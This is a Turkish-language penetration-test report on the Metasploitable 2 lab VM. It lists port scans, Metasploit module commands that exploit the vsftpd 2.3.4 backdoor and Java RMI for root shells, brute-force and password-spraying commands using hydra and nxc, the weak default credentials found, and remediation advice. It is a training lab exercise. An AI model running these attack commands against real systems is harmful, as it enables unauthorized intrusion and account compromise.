# Metasploitable 2 - Sızma Testi Raporu

**Hedef:** Metasploitable 2  
**Hedef IP Adresi:** 192.168.184.129  
**Saldırgan IP Adresi:** 192.168.184.128  
**Tarih:** 16.10.2025

-----

## 1\. Keşif ve Bilgi Toplama (Reconnaissance & Enumeration)

Sızma testinin ilk adımı, hedef sistem üzerindeki açık portların ve çalışan servislerin tespit edilmesidir. Süreç, verimliliği artırmak amacıyla iki aşamalı bir yaklaşımla gerçekleştirilmiştir.

### 1.1. Hızlı Port Taraması (Rustscan)

İlk olarak, hedef sistemdeki tüm açık portları en yüksek hızda tespit etmek için `rustscan` aracı kullanılmıştır.

**Komut:**

```bash
rustscan -a 192.168.184.129 -g
```

**Sonuç:**
<img src="resimler/rustscan.png" width="100%">

### 1.2. Detaylı Servis Analizi (Nmap)

İkinci aşamada, `rustscan` ile tespit edilen açık portlar üzerinde `nmap` kullanılarak detaylı servis, versiyon (`-sV`) ve işletim sistemi (`-O`) analizi yapılmıştır. Bu odaklı yaklaşım, tarama süresini önemli ölçüde kısaltmıştır.

**Komut:**

```bash
nmap -sSV -O -p 21,22,23,25,53,80,111,139,445,512,513,514,1099,1524,2049,2121,3306,3632,5432,5900,6000,6667,6697,8009,8180,8787,52107,52966,57963,59226 192.168.184.129
```

**Tarama Sonuçları:**
Detaylı tarama sonucunda sömürülebilecek birden fazla kritik servis ve versiyon tespit edilmiştir:  
<img src="resimler/nmap.png" width="100%">

-----

## 2\. Zafiyet Analizi ve Sömürme (Vulnerability Analysis & Exploitation)

Keşif aşamasında tespit edilen servisler üzerinde sızma denemeleri gerçekleştirilmiştir.

### 2.1. Vektör: vsftpd v2.3.4 Backdoor

**Analiz:**
21 numaralı portta çalışan `vsftpd 2.3.4` versiyonu üzerine yapılan araştırmalarda, bu sürümün indirme arşivine eklenmiş kötü amaçlı bir arka kapı (backdoor) içerdiği bilinmektedir. Bu zafiyet, Metasploit Framework kullanılarak sömürülmüştür.

**Sömürme Adımları:**

```bash
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.184.129
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run
```

**Kanıt (Proof of Concept):**
Exploit başarıyla çalıştırılmış ve `whoami` komutunun çıktısı, hedef sistemde **`root`** yetkilerinde oturum elde edildiğini doğrulamıştır.
<img src="resimler/image-5.png" width="100%">

### 2.2. Vektör: Telnet Parola Püskürtme Saldırısı

**Analiz:**
Telnet servisi, zayıf veya varsayılan parolalarla yapılandırıldığında kaba kuvvet saldırılarına karşı savunmasız kalır. Hesap kilitleme politikalarını tetiklemekten kaçınmak amacıyla, `telnet_login` modülü ile bir parola püskürtme saldırısı gerçekleştirilmiştir.

**Komutlar:**

```bash
msf6 > use auxiliary/scanner/telnet/telnet_login
msf6 auxiliary(scanner/telnet/telnet_login) > set RHOSTS 192.168.184.129
msf6 auxiliary(scanner/telnet/telnet_login) > set USER_FILE /home/kali/Desktop/user.txt
msf6 auxiliary(scanner/telnet/telnet_login) > set PASS_FILE /home/kali/Desktop/pass.txt
msf6 auxiliary(scanner/telnet/telnet_login) > run
```

**Kanıt (Proof of Concept):**
Saldırı sonucunda `user:user` ve `msfadmin:msfadmin` olmak üzere iki adet geçerli kimlik bilgisi tespit edilmiştir.
<img src="resimler/image-6.png" width="100%">

### 2.3. Vektör: SSH Parola Püskürtme Saldırısı (NXC ile)

**Analiz:**
SSH servisine yönelik, modern ve etkili bir araç olan `nxc` (NetExec) kullanılarak bir parola püskürtme saldırısı gerçekleştirilmiştir. `--continue-on-success` parametresi, ilk başarılı girişten sonra bile denemelere devam edilmesini sağlamıştır.

**Komut:**

```bash
nxc ssh 192.168.184.129 -u user.txt -p pass.txt --continue-on-success
```

**Kanıt (Proof of Concept):**
Saldırı sonucunda `nxc` çıktısı, başarılı girişleri `(Pwned!)` olarak işaretleyerek birden fazla zayıf hesabı doğrulamıştır.
<img src="resimler/image-8.png" width="100%">

### 2.4. Vektör: Samba (SMB) Zayıf Parola Zafiyeti (Hydra)

**Analiz:**
Kritik bir dosya paylaşım servisi olan Samba'ya yönelik, `hydra` aracı kullanılarak bir kaba kuvvet saldırısı gerçekleştirilmiştir.

**Komut:**

```bash
hydra -L /home/kali/Desktop/user.txt -P /home/kali/Desktop/pass.txt 192.168.184.129 smb
```

**Kanıt (Proof of Concept):**
`hydra` aracı, belirtilen listelerdeki denemeler sonucunda geçerli kimlik bilgilerini başarıyla tespit etmiştir.
<img src="resimler/image-7.png" width="100%">

### 2.5. Vektör: Java RMI Server Uzaktan Kod Çalıştırma (RCE)

**Analiz:**
Java RMI servisi, uzaktan kod çalıştırma (RCE) zafiyetine sahiptir. Bu kritik zafiyet, saldırganın hedef sistem üzerinde doğrudan komut çalıştırmasına olanak tanır. Saldırı, Metasploit Framework'ün `java_rmi_server` exploit modülü ile gerçekleştirilmiştir.

**Sömürme Adımları:**

```bash
msf6 > use exploit/multi/misc/java_rmi_server
msf6 exploit(multi/misc/java_rmi_server) > set RHOSTS 192.168.184.129
msf6 exploit(multi/misc/java_rmi_server) > run
meterpreter > shell
```

**Kanıt (Proof of Concept):**
Exploit sonucunda elde edilen Meterpreter oturumu üzerinden `shell` komutuna geçilmiş ve `whoami` komutu, sisteme **`root`** yetkilerinde tam erişim sağlandığını doğrulamıştır.        
<img src="resimler/image-11.png" width="100%">

-----

## 3\. Sonuç ve İyileştirme Önerileri

Metasploitable 2 sanal makinesi üzerinde gerçekleştirilen sızma testi sonucunda, sistemde birden fazla kritik zafiyet tespit edilmiş ve `root` yetkilerinde tam erişim sağlanmıştır. Tespit edilen zafiyetler, hem güncel olmayan servislerden hem de zayıf parola politikaları gibi temel güvenlik yapılandırma hatalarından kaynaklanmaktadır.

Aşağıda, sistemin güvenliğini artırmak için atılması gereken öncelikli adımlar listelenmiştir:

1.  **Yama ve Sürüm Yönetimi (Patch & Version Management):**

      * **Bulgu:** `vsftpd 2.3.4`, `UnrealIRCd` ve `Java RMI` gibi servislerin bilinen ve kritik zafiyetler içeren sürümleri kullanılmaktadır.
      * **Öneri:** Sistemdeki tüm servislerin ve uygulamaların düzenli olarak denetlenmesi, güvenlik bültenlerinin takip edilerek kritik zafiyetler içeren sürümlerin acilen güncellenmesi veya daha güvenli alternatiflerle değiştirilmesi gerekmektedir.

2.  **Kimlik Bilgisi ve Parola Güvenliği:**

      * **Bulgu:** `Telnet`, `SSH` ve `Samba` servislerinde `msfadmin:msfadmin`, `user:user` gibi kolay tahmin edilebilir ve varsayılan parolalar kullanılmaktadır.
      * **Öneri:** Kurum genelinde, büyük/küçük harf, rakam ve özel karakter içeren karmaşık bir parola politikası zorunlu kılınmalıdır. Varsayılan parolalar ilk kurulumda mutlaka değiştirilmeli ve düzenli parola denetimleri yapılmalıdır.

3.  **Saldırı Yüzeyinin Azaltılması (Attack Surface Reduction):**

      * **Bulgu:** Sistemde, `Telnet` gibi şifrelenmemiş ve güvensiz protokollere sahip servisler de dahil olmak üzere, işlevsel olarak gerekli olmayan çok sayıda port ve servis çalışmaktadır.
      * **Öneri:** Sistem üzerinde sadece operasyonel olarak gerekli olan servisler ve portlar açık bırakılmalıdır. `Telnet` gibi güvensiz servisler devre dışı bırakılarak yerlerine `SSH` gibi şifreli ve güvenli alternatifler kullanılmalıdır. Güvenlik duvarı (firewall) kuralları ile erişimler sıkı bir şekilde kısıtlanmalıdır.